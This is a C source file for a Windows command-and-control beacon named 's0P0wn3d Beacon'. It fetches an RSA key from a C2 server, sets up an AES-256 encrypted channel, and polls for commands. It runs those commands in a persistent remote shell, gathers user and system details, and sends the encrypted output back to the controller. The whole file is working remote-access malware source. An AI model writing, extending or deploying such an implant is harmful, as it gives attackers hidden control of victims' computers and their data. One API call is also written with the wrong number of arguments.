/*
 * agent/main.c — s0P0wn3d Beacon (M2)
 *
 * Windows agent with:
 *   - RSA-2048 key exchange (one-time handshake)
 *   - AES-256-CBC encrypted communication
 *   - Persistent shell session
 *
 * Handshake flow:
 *   1. GET /key → receive RSA public key (base64 PEM)
 *   2. Generate 32-byte random session key
 *   3. Encrypt session key with RSA public key (OAEP)
 *   4. POST /handshake with base64(RSA_ciphertext)
 *   5. All subsequent traffic is AES-256-CBC encrypted
 *
 * Build: x86_64-w64-mingw32-gcc (MinGW-w64) + OpenSSL
 * ATT&CK: T1059.003, T1071.001, T1573
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <winsock2.h>
#include <objbase.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "../shared/protocol.h"
#include "../shared/http.h"
#include "../shared/crypto.h"
#include "../shared/cJSON.h"
#include "shell.h"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "ole32.lib")

/* ── Session state ─────────────────────────────────────────────────── */

typedef struct {
    char     session_id[MAX_SESSION_ID];
    unsigned char session_key[AES_KEY_SIZE];
    int      handshake_done;
    int      seq;
} agent_state_t;

static agent_state_t g_state;

/* ── Session ID generation ─────────────────────────────────────────── */

static void generate_session_id(char *out, size_t out_size)
{
    GUID guid;
    CoCreateGuid(&guid, NULL);
    snprintf(out, out_size,
             "%08lX-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X",
             (unsigned long)guid.Data1,
             guid.Data2, guid.Data3,
             guid.Data4[0], guid.Data4[1],
             guid.Data4[2], guid.Data4[3],
             guid.Data4[4], guid.Data4[5],
             guid.Data4[6], guid.Data4[7]);
}

/* ── System info ───────────────────────────────────────────────────── */

static void get_system_info(char *out, size_t out_size)
{
    char username[256] = "";
    DWORD username_len = sizeof(username);
    GetUserNameA(username, &username_len);

    char os_ver[256] = "";
    OSVERSIONINFOA osvi;
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    GetVersionExA(&osvi);
    snprintf(os_ver, sizeof(os_ver), "Windows %u.%u (build %u)",
             osvi.dwMajorVersion, osvi.dwMinorVersion, osvi.dwBuildNumber);

    snprintf(out, out_size,
             "user: %s\nos: %s\npid: %lu\n",
             username, os_ver, GetCurrentProcessId());
}

/* ── Crypto helpers ────────────────────────────────────────────────── */

/*
 * Encrypt a JSON string for transmission.
 * Output: base64(IV + AES_ciphertext)
 */
static int encrypt_for_send(const char *plaintext,
                            char *out_b64, size_t out_b64_size)
{
    unsigned char encrypted[MAX_ENCRYPTED_LEN];
    size_t enc_len = 0;

    if (crypto_aes_encrypt(g_state.session_key,
                           (const unsigned char *)plaintext,
                           strlen(plaintext),
                           encrypted, &enc_len) != 0)
        return -1;

    return crypto_base64_encode(encrypted, enc_len, out_b64, out_b64_size);
}

/*
 * Decrypt a received base64 string.
 * Input: base64(IV + AES_ciphertext)
 * Output: plaintext JSON
 */
static int decrypt_received(const char *b64_input,
                            char *out_plaintext, size_t out_plaintext_size)
{
    unsigned char decoded[MAX_ENCRYPTED_LEN];
    size_t dec_len = 0;

    if (crypto_base64_decode(b64_input, strlen(b64_input),
                             decoded, &dec_len) != 0)
        return -1;

    unsigned char plaintext[MAX_DECRYPTED_LEN];
    size_t plain_len = 0;

    if (crypto_aes_decrypt(g_state.session_key,
                           decoded, dec_len,
                           plaintext, &plain_len) != 0)
        return -1;

    if (plain_len >= out_plaintext_size)
        plain_len = out_plaintext_size - 1;

    memcpy(out_plaintext, plaintext, plain_len);
    out_plaintext[plain_len] = '\0';
    return 0;
}

/* ── Handshake ─────────────────────────────────────────────────────── */

static int perform_handshake(void)
{
    char resp_buf[4096];
    char pub_pem[2048];
    char b64_pub[3072];
    unsigned char rsa_ciphertext[256];
    size_t rsa_ciphertext_len = 0;
    char b64_ciphertext[512];
    char post_resp[256];

    printf("[agent] performing handshake...\n");

    /* Step 1: GET /key → receive RSA public key (base64 PEM) */
    long len = http_get(C2_HOST, C2_PORT, EP_KEY, resp_buf, sizeof(resp_buf));
    if (len <= 0) {
        fprintf(stderr, "[agent] handshake: failed to GET /key\n");
        return -1;
    }

    /* Decode base64 to get PEM */
    if (crypto_base64_decode(resp_buf, strlen(resp_buf),
                             (unsigned char *)pub_pem,
                             (size_t *)&len) != 0) {
        fprintf(stderr, "[agent] handshake: failed to decode public key\n");
        return -1;
    }
    pub_pem[len] = '\0';

    /* Step 2: Generate 32-byte random session key */
    if (crypto_random(g_state.session_key, AES_KEY_SIZE) != 0) {
        fprintf(stderr, "[agent] handshake: failed to generate session key\n");
        return -1;
    }

    /* Step 3: Encrypt session key with RSA public key (OAEP) */
    if (crypto_rsa_encrypt(pub_pem,
                           g_state.session_key, AES_KEY_SIZE,
                           rsa_ciphertext, &rsa_ciphertext_len) != 0) {
        fprintf(stderr, "[agent] handshake: RSA encrypt failed\n");
        return -1;
    }

    /* Step 4: POST /handshake with base64(RSA_ciphertext) */
    if (crypto_base64_encode(rsa_ciphertext, rsa_ciphertext_len,
                             b64_ciphertext, sizeof(b64_ciphertext)) != 0) {
        fprintf(stderr, "[agent] handshake: base64 encode failed\n");
        return -1;
    }

    len = http_post(C2_HOST, C2_PORT, EP_HANDSHAKE,
                    b64_ciphertext, post_resp, sizeof(post_resp));
    if (len <= 0) {
        fprintf(stderr, "[agent] handshake: failed to POST /handshake\n");
        return -1;
    }

    g_state.handshake_done = 1;
    printf("[agent] handshake complete — AES-256-CBC session established\n");
    return 0;
}

/* ── Command dispatcher ────────────────────────────────────────────── */

typedef struct {
    const char *cmd;
    const char *args;
    int         seq;
} command_t;

static void dispatch_command(const command_t *cmd,
                             shell_session_t *shell,
                             char *output, size_t output_size)
{
    output[0] = '\0';

    if (strcmp(cmd->cmd, CMD_SHELL) == 0) {
        if (!shell->active) {
            if (shell_start(shell) != 0) {
                strncpy(output, "shell_start_error", output_size - 1);
                return;
            }
        }
        if (cmd->args && cmd->args[0] != '\0') {
            if (shell_exec(shell, cmd->args, output, output_size) != 0) {
                strncpy(output, "shell_exec_error", output_size - 1);
                shell_stop(shell);
            }
        } else {
            snprintf(output, output_size, "shell_active (pid: %lu)\n",
                     GetProcessId(shell->hProcess));
        }

    } else if (strcmp(cmd->cmd, CMD_SHELL_STOP) == 0) {
        if (shell->active) {
            shell_stop(shell);
            snprintf(output, output_size, "shell_stopped\n");
        } else {
            snprintf(output, output_size, "shell_not_active\n");
        }

    } else if (strcmp(cmd->cmd, CMD_INFO) == 0) {
        get_system_info(output, output_size);

    } else {
        snprintf(output, output_size, "unknown_cmd: %s\n", cmd->cmd);
    }
}

/* ── Beacon loop ───────────────────────────────────────────────────── */

static void beacon_loop(void)
{
    shell_session_t shell;
    memset(&shell, 0, sizeof(shell));

    char resp_buf[MAX_OUTPUT_LEN];
    char plaintext_buf[MAX_OUTPUT_LEN];
    char output_buf[MAX_OUTPUT_LEN];
    char encrypted_buf[MAX_ENCRYPTED_LEN];
    char post_body[MAX_ENCRYPTED_LEN];
    char post_resp[256];

    int poll_count = 0;

    for (;;) {
        poll_count++;

        /* If handshake not done, perform it */
        if (!g_state.handshake_done) {
            if (perform_handshake() != 0) {
                Sleep(POLL_INTERVAL * 1000);
                continue;
            }
        }

        /* 1. Poll controller (GET /ping) */
        long len = http_get(C2_HOST, C2_PORT, EP_PING, resp_buf, sizeof(resp_buf));
        if (len <= 0) {
            fprintf(stderr, "[agent] poll #%d: no response\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        /* 2. Decrypt response */
        if (decrypt_received(resp_buf, plaintext_buf, sizeof(plaintext_buf)) != 0) {
            fprintf(stderr, "[agent] poll #%d: decrypt failed\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        /* 3. Parse JSON */
        cJSON *root = cJSON_Parse(plaintext_buf);
        if (!root) {
            fprintf(stderr, "[agent] poll #%d: invalid JSON after decrypt\n", poll_count);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        /* Extract fields */
        command_t cmd;
        cmd.cmd  = CMD_NONE;
        cmd.args = "";
        cmd.seq  = 0;

        cJSON *cmd_json  = cJSON_GetObjectItem(root, "cmd");
        cJSON *args_json = cJSON_GetObjectItem(root, "args");
        cJSON *seq_json  = cJSON_GetObjectItem(root, "seq");

        if (cJSON_IsString(cmd_json) && cmd_json->valuestring[0] != '\0')
            cmd.cmd = cmd_json->valuestring;
        if (cJSON_IsString(args_json))
            cmd.args = args_json->valuestring;
        if (cJSON_IsNumber(seq_json))
            cmd.seq = (int)seq_json->valuedouble;

        /* 4. Heartbeat (no command) */
        if (cmd.cmd == CMD_NONE || strcmp(cmd.cmd, CMD_NONE) == 0) {
            cJSON_Delete(root);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        printf("[agent] poll #%d: cmd='%s' args='%s' seq=%d\n",
               poll_count, cmd.cmd, cmd.args, cmd.seq);

        /* 5. Dispatch */
        dispatch_command(&cmd, &shell, output_buf, sizeof(output_buf));

        /* 6. Build result JSON */
        cJSON *result = cJSON_CreateObject();
        cJSON_AddStringToObject(result, "output", output_buf);
        cJSON_AddStringToObject(result, "session", g_state.session_id);
        cJSON_AddNumberToObject(result, "seq", cmd.seq);
        cJSON_AddStringToObject(result, "status", "ok");

        char *result_str = cJSON_PrintUnformatted(result);

        /* 7. Encrypt and POST */
        if (encrypt_for_send(result_str, post_body, sizeof(post_body)) != 0) {
            fprintf(stderr, "[agent] poll #%d: encrypt failed\n", poll_count);
            free(result_str);
            cJSON_Delete(result);
            cJSON_Delete(root);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        http_post(C2_HOST, C2_PORT, EP_RESULT, post_body, post_resp, sizeof(post_resp));
        printf("[agent] poll #%d: encrypted result sent (%zu bytes plaintext)\n",
               poll_count, strlen(output_buf));

        free(result_str);
        cJSON_Delete(result);
        cJSON_Delete(root);

        /* 8. Sleep */
        Sleep(POLL_INTERVAL * 1000);
    }

    shell_stop(&shell);
}

/* ── Entry point ───────────────────────────────────────────────────── */

int main(void)
{
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        fprintf(stderr, "[agent] WSAStartup failed\n");
        return 1;
    }

    CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);

    /* Initialize state */
    memset(&g_state, 0, sizeof(g_state));
    generate_session_id(g_state.session_id, sizeof(g_state.session_id));
    g_state.handshake_done = 0;
    g_state.seq = 0;

    printf("[agent] ═══════════════════════════════════════════\n");
    printf("[agent]  s0P0wn3d Beacon — M2 (Encrypted Channel)\n");
    printf("[agent] ═══════════════════════════════════════════\n");
    printf("[agent] session: %s\n", g_state.session_id);
    printf("[agent] target:  %s:%d\n", C2_HOST, C2_PORT);
    printf("[agent] poll:    %ds\n", POLL_INTERVAL);
    printf("[agent] crypto:  RSA-2048-OAEP + AES-256-CBC\n");
    printf("[agent] ═══════════════════════════════════════════\n");

    beacon_loop();

    CoUninitialize();
    WSACleanup();
    return 0;
}